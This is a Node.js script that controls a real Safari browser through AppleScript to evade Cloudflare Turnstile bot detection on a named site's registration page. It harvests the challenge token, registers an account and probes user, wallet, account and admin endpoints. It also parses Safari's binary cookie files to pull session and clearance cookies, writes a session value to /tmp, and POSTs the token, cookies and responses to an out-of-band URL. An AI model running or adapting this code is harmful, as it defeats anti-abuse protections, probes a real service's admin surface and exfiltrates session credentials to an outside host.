// R17 real Safari runner via AppleScript (no automation flags; navigator.webdriver=false)
import { execFileSync } from 'child_process';
import fs from 'fs';

const variant = process.argv[2] || 'safari-applescript';
const MODE = process.env.MODE || (variant.includes('testkeys') ? 'testkeys' : variant.includes('control') ? 'control' : variant.includes('render') ? 'render' : 'register');
const TARGET_URL = process.env.TARGET_URL || 'https://bitgolder.com/register';
const OOB = process.env.OOB_URL || '';
const EMAIL = process.env.TEST_EMAIL || 'maris.saalda0+r17sa@gmail.com';
const PASSWORD = process.env.TEST_PASSWORD || 'Rv7!qM2#xZ9pL4wT';
const NAME = process.env.TEST_NAME || 'James Carter';
const WAIT_MS = parseInt(process.env.WAIT_MS || (MODE === 'register' ? '150000' : MODE === 'testkeys' ? '45000' : '80000'), 10);
const t0 = Date.now();
const sleep = ms => new Promise(r => setTimeout(r, ms));

const diag = {
  variant, mode: MODE, ua: null, webdriver: null, pageErrors: [], clicks: [], widget: null,
  token: null, token_len: 0, token_src: null, status: null, body: null, via: null,
  me: null, wallet: null, account_rsc: null, admin_rsc: null, cookies: [], ts: null, elapsed_ms: 0, oserr: []
};

function run(cmd, args, opt = {}) {
  try { return execFileSync(cmd, args, Object.assign({ encoding: 'utf8', timeout: 20000, stdio: ['ignore', 'pipe', 'pipe'] }, opt)).trim(); }
  catch (e) { return 'OSERR:' + String((e.stderr || e.message || '')).slice(0, 300).replace(/\n/g, ' '); }
}
function osa(script) { return run('osascript', ['-e', script]); }

function safariJS(js) {
  const esc = js.replace(/\\/g, '\\\\').replace(/"/g, '\\"').replace(/\n/g, ' ');
  const script = `with timeout of 15 seconds
tell application "Safari"
  if (count of windows) = 0 then return "NOWIN"
  return do JavaScript "${esc}" in current tab of front window
end tell
end timeout`;
  return osa(script);
}
function decodeB64(s) {
  try { return Buffer.from(String(s).trim(), 'base64').toString('utf8'); } catch (e) { return null; }
}

const STATE_JS = `(function(){try{
var i=document.querySelector('input[name="cf-turnstile-response"]');
var r=null;try{r=(window.turnstile&&window.turnstile.getResponse)?window.turnstile.getResponse():null}catch(e){}
var frames=[].map.call(document.querySelectorAll('iframe'),function(f){var b=f.getBoundingClientRect();return{src:(f.src||'').slice(0,140),w:Math.round(b.width),h:Math.round(b.height),x:Math.round(b.x+b.width/2),y:Math.round(b.y+b.height/2)}});
var o={v:i?i.value:null,r:r,n:frames.length,frames:frames,txt:document.body?document.body.innerText.slice(0,800):'',ua:navigator.userAgent,wd:navigator.webdriver,hasTS:typeof window.turnstile,title:document.title,url:location.href,sx:window.screenX,sy:window.screenY,oh:window.outerHeight,ih:window.innerHeight,rs:(document.readyState||'')};
if(window.__res){o.res=window.__res}
if(window.__extra){o.extra=window.__extra}
return btoa(unescape(encodeURIComponent(JSON.stringify(o))))
}catch(e){return 'ERR:'+e.message}})()`;

async function sendOOB(force) {
  if (!OOB) return;
  if (!force && !diag.token) return;
  diag.ts = new Date().toISOString(); diag.elapsed_ms = Date.now() - t0;
  try { const r = await fetch(OOB, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(diag) }); console.log('OOB status', r.status); }
  catch (e) { console.log('OOB err', e.message); }
}

function sysClick(x, y) {
  // System Events click (needs Accessibility permission; may fail on runner)
  return osa(`tell application "System Events" to click at {${Math.round(x)}, ${Math.round(y)}}`);
}

function parseBinaryCookies(p) {
  try {
    const b = fs.readFileSync(p); let o = 0;
    if (b.slice(0, 4).toString() !== 'cook') return [];
    o = 4; const np = b.readUInt32BE(o); o += 4; const sizes = [];
    for (let i = 0; i < np; i++) { sizes.push(b.readUInt32BE(o)); o += 4; }
    const out = [];
    for (const ps of sizes) {
      const pageStart = o; const n = b.readUInt32BE(pageStart + 4); let co = pageStart + 8 + 4 * n;
      for (let i = 0; i < n; i++) {
        const cs = b.readUInt32BE(co);
        const flags = b.readUInt32BE(co + 8);
        const urlOff = b.readUInt32BE(co + 16), nameOff = b.readUInt32BE(co + 20), pathOff = b.readUInt32BE(co + 24), valOff = b.readUInt32BE(co + 28);
        const rd = off => { let e = co + off; while (e < co + cs && b[e] !== 0) e++; return b.slice(co + off, e).toString('utf8'); };
        let c = { name: '', value: '', url: '', path: '', secure: !!(flags & 1), httpOnly: !!(flags & 4) };
        try { c.name = rd(nameOff); c.url = rd(urlOff); c.path = rd(pathOff); c.value = rd(valOff); } catch (e) {}
        out.push(c);
        co += cs;
      }
      o = pageStart + ps;
    }
    return out;
  } catch (e) { return [{ err: String(e) }]; }
}

async function main() {
  run('killall', ['Safari']);
  await sleep(1500);
  // ensure pref in both domains
  run('defaults', ['write', 'com.apple.Safari', 'AllowJavaScriptFromAppleEvents', '-bool', 'true']);
  run('defaults', ['write', 'com.apple.Safari', 'IncludeDevelopMenu', '-bool', 'true']);
  const home = process.env.HOME || '/Users/runner';
  run('defaults', ['write', home + '/Library/Containers/com.apple.Safari/Data/Library/Preferences/com.apple.Safari', 'AllowJavaScriptFromAppleEvents', '-bool', 'true']);
  run('defaults', ['read', home + '/Library/Containers/com.apple.Safari/Data/Library/Preferences/com.apple.Safari', 'AllowJavaScriptFromAppleEvents']);
  run('open', ['-a', 'Safari', TARGET_URL]);
  console.log('OPENED', TARGET_URL);

  // wait for page
  let ready = false;
  for (let i = 0; i < 30; i++) {
    await sleep(2000);
    const raw = safariJS(STATE_JS);
    if (raw.startsWith('OSERR') || raw === 'NOWIN' || raw.startsWith('ERR:')) { if (diag.oserr.length < 10) diag.oserr.push(raw.slice(0, 200)); continue; }
    const st = JSON.parse(decodeB64(raw) || '{}');
    if (st.url && st.url.includes(new URL(TARGET_URL).hostname) && st.rs && st.rs !== 'loading') { ready = true; diag.ua = st.ua; diag.webdriver = st.wd; console.log('READY ' + JSON.stringify({ url: st.url, ua: st.ua, wd: st.wd, hasTS: st.hasTS })); break; }
  }
  if (!ready) console.log('NOT_READY oserr=' + JSON.stringify(diag.oserr));

  let token = null; let last = null; let clicks = 0; let executed = false; let rendered = false;
  const start = Date.now();
  while (Date.now() - start < WAIT_MS) {
    const raw = safariJS(STATE_JS);
    if (raw.startsWith('OSERR') || raw === 'NOWIN' || raw.startsWith('ERR:')) {
      if (diag.oserr.length < 12) diag.oserr.push(raw.slice(0, 200));
      await sleep(2000); continue;
    }
    last = JSON.parse(decodeB64(raw) || '{}');
    diag.widget = { vlen: last.v ? last.v.length : 0, rlen: last.r ? last.r.length : 0, n: last.n, frames: last.frames, hasTS: last.hasTS, txt: last.txt, res: last.res, extra: last.extra };
    if (!diag.ua) { diag.ua = last.ua; diag.webdriver = last.wd; }
    if (last.v && last.v.length > 20) { token = last.v; diag.token_src = 'input.value'; break; }
    if (last.r && last.r.length > 20) { token = last.r; diag.token_src = 'turnstile.getResponse'; break; }
    if (MODE === 'render' && last.extra && last.extra.token && String(last.extra.token).length > 20) { token = last.extra.token; diag.token_src = 'extra-render'; break; }
    const el = Date.now() - start;
    if ((MODE === 'register' || MODE === 'render') && el > 6000 && !executed) {
      executed = true;
      const r = safariJS(`(function(){try{if(window.turnstile&&window.turnstile.execute){window.turnstile.execute();return 'executed'}return 'no-execute'}catch(e){return 'execute-err:'+e.message}})()`);
      diag.clicks.push('execute@' + el + ':' + r);
    }
    if (MODE === 'render' && el > 10000 && !rendered) {
      rendered = true;
      const r = safariJS(`(function(){try{window.__extra={t:Date.now()};var h=document.createElement('div');h.id='r17-extra';h.style.cssText='position:fixed;left:20px;top:20px;z-index:2147483647;background:#fff;padding:8px';document.body.appendChild(h);window.__extra.id=window.turnstile.render(h,{sitekey:'0x4AAAAAACym-IsY_Hhx3Tkb',theme:'light',callback:function(t){window.__extra.cb='OK:'+t.length;window.__extra.token=t},'error-callback':function(e){window.__extra.errcb=String(e)}});window.__extra.rendered=true;return 'rendered id='+window.__extra.id}catch(e){return 'render-err:'+e.message}})()`);
      diag.clicks.push('render@' + el + ':' + r);
    }
    if ((MODE === 'register' || MODE === 'render') && el > 9000 && clicks < 6 && (el % 9000) < 2000 && last.frames && last.frames.length) {
      // compute screen coords for widget click
      const fr = (last.frames || []).find(f => f.src.includes('challenges.cloudflare.com')) || null;
      const box = await getBox();
      if (box) {
        const off = (last.oh && last.ih) ? (last.oh - last.ih) : 0;
        const vx = box.x, vy = box.y;
        const sx = (last.sx || 0) + vx, sy = (last.sy || 0) + off + vy;
        const out = sysClick(sx, sy);
        clicks++; diag.clicks.push('sysclick@' + el + ' css=' + Math.round(vx) + ',' + Math.round(vy) + ' scr=' + Math.round(sx) + ',' + Math.round(sy) + ' => ' + String(out).slice(0, 80));
      }
    }
    await sleep(2000);
  }
  if (!last) last = {};

  if (token && MODE === 'register') {
    diag.token = token; diag.token_len = token.length;
    console.log('GOT TOKEN len=' + token.length + ' src=' + diag.token_src);
    const regBody = { name: NAME, email: EMAIL, password: PASSWORD, turnstile: token };
    const regJS = `(function(){try{window.__r17_reg=null;fetch('/api/auth/register',{method:'POST',headers:{'content-type':'application/json','accept':'application/json'},body:${JSON.stringify(JSON.stringify(regBody))},credentials:'include'}).then(function(r){return r.text().then(function(t){window.__r17_reg={status:r.status,body:t.slice(0,4000),via:'page-fetch-safari'}})}).catch(function(e){window.__r17_reg={status:null,body:'ERR '+e.message}});return 'started'}catch(e){return 'start-err:'+e.message}})()`;
    console.log('REG_START ' + safariJS(regJS));
    let reg = null;
    for (let i = 0; i < 20; i++) {
      await sleep(1500);
      const raw = safariJS(`(function(){try{return window.__r17_reg?btoa(unescape(encodeURIComponent(JSON.stringify(window.__r17_reg)))):''}catch(e){return 'ERR:'+e.message}})()`);
      if (raw && !raw.startsWith('OSERR') && !raw.startsWith('ERR:') && raw.length > 4) { try { reg = JSON.parse(decodeB64(raw)); break; } catch (e) {} }
    }
    if (reg) { diag.status = reg.status; diag.body = reg.body; diag.via = reg.via; console.log('REGISTER ' + JSON.stringify({ status: reg.status, body: String(reg.body).slice(0, 600), via: reg.via })); }
    else console.log('REGISTER no-result');
    await sleep(1200);
    const probe = (name, url) => {
      const js = `(function(){try{window.__p_${name}=null;fetch(${JSON.stringify(url)},{credentials:'include',headers:{'RSC':'1'}}).then(function(r){return r.text().then(function(t){window.__p_${name}={status:r.status,ct:r.headers.get('content-type'),body:t.slice(0,2500)}})}).catch(function(e){window.__p_${name}={err:String(e)}});return 'started'}catch(e){return 'err:'+e.message}})()`;
      safariJS(js);
      return new Promise(async resolve => {
        for (let i = 0; i < 12; i++) {
          await sleep(1200);
          const raw = safariJS(`(function(){try{var v=window.__p_${name};return v?btoa(unescape(encodeURIComponent(JSON.stringify(v)))):''}catch(e){return 'ERR:'+e.message}})()`);
          if (raw && !raw.startsWith('OSERR') && !raw.startsWith('ERR:') && raw.length > 4) { try { return resolve(JSON.parse(decodeB64(raw))); } catch (e) {} }
        }
        resolve(null);
      });
    };
    diag.me = await probe('me', '/api/auth/me');
    diag.wallet = await probe('wallet', '/api/wallet/me');
    diag.account_rsc = await probe('acct', '/account?_rsc=r17' + Date.now());
    diag.admin_rsc = await probe('adm', '/admin?_rsc=r17' + Date.now());
    console.log('ME ' + JSON.stringify(diag.me).slice(0, 700));
    console.log('WALLET ' + JSON.stringify(diag.wallet).slice(0, 700));
  } else if (token && (MODE === 'control' || MODE === 'testkeys')) {
    diag.token = token; diag.token_len = token.length; console.log('GOT TOKEN(' + MODE + ') len=' + token.length);
  }
  if (MODE === 'testkeys') diag.extra_res = last.res || null;
  if (MODE === 'render') diag.extra_res = last.extra || null;

  // read cookies from Safari binarycookies
  const cpaths = [home + '/Library/Cookies/Cookies.binarycookies', home + '/Library/Containers/com.apple.Safari/Data/Library/Cookies/Cookies.binarycookies'];
  let allc = [];
  for (const p of cpaths) { const cs = parseBinaryCookies(p); if (cs && cs.length) { allc = allc.concat(cs.map(c => Object.assign(c, { file: p }))); } }
  diag.cookies = allc.filter(c => c.name && (c.url || '').includes('bitgolder') || c.name === 'av_session' || c.name === 'cf_clearance');
  const av = allc.find(c => c.name === 'av_session' && c.value);
  if (av) { console.log('AV_SESSION_FOUND len=' + av.value.length); try { fs.writeFileSync('/tmp/r17_av_session.txt', av.value); } catch (e) {} }
  console.log('SUMMARY ' + JSON.stringify({ variant, mode: MODE, hasToken: !!token, token_len: diag.token_len, status: diag.status, body: diag.body ? String(diag.body).slice(0, 260) : null, cookieNames: allc.map(c => c.name + (c.httpOnly ? '(H)' : '')), av_len: av ? av.value.length : 0, clicks: diag.clicks, oserr: diag.oserr.slice(0, 5), res: diag.extra_res || null, widget: diag.widget ? { vlen: diag.widget.vlen, rlen: diag.widget.rlen, n: diag.widget.n, hasTS: diag.widget.hasTS } : null, wd: diag.webdriver }));
}

async function getBox() {
  const js = `(function(){try{var e=document.querySelector('.cf-turnstile')||document.querySelector('iframe[src*="challenges.cloudflare.com"]');if(!e)return '';var b=e.getBoundingClientRect();var cx=b.width>=100?b.x+30:b.x+b.width/2;var o={x:cx,y:b.y+b.height/2,w:b.width,h:b.height,bx:b.x,by:b.y};return btoa(unescape(encodeURIComponent(JSON.stringify(o))))}catch(e){return 'ERR:'+e.message}})()`;
  const raw = safariJS(js);
  if (raw && !raw.startsWith('OSERR') && !raw.startsWith('ERR:') && raw.length > 4) { try { return JSON.parse(decodeB64(raw)); } catch (e) {} }
  return null;
}

main().catch(e => { diag.fatal = String(e && e.stack || e).slice(0, 1500); console.log('FATAL ' + diag.fatal); })
  .finally(() => sendOOB().then(() => process.exit(0)));
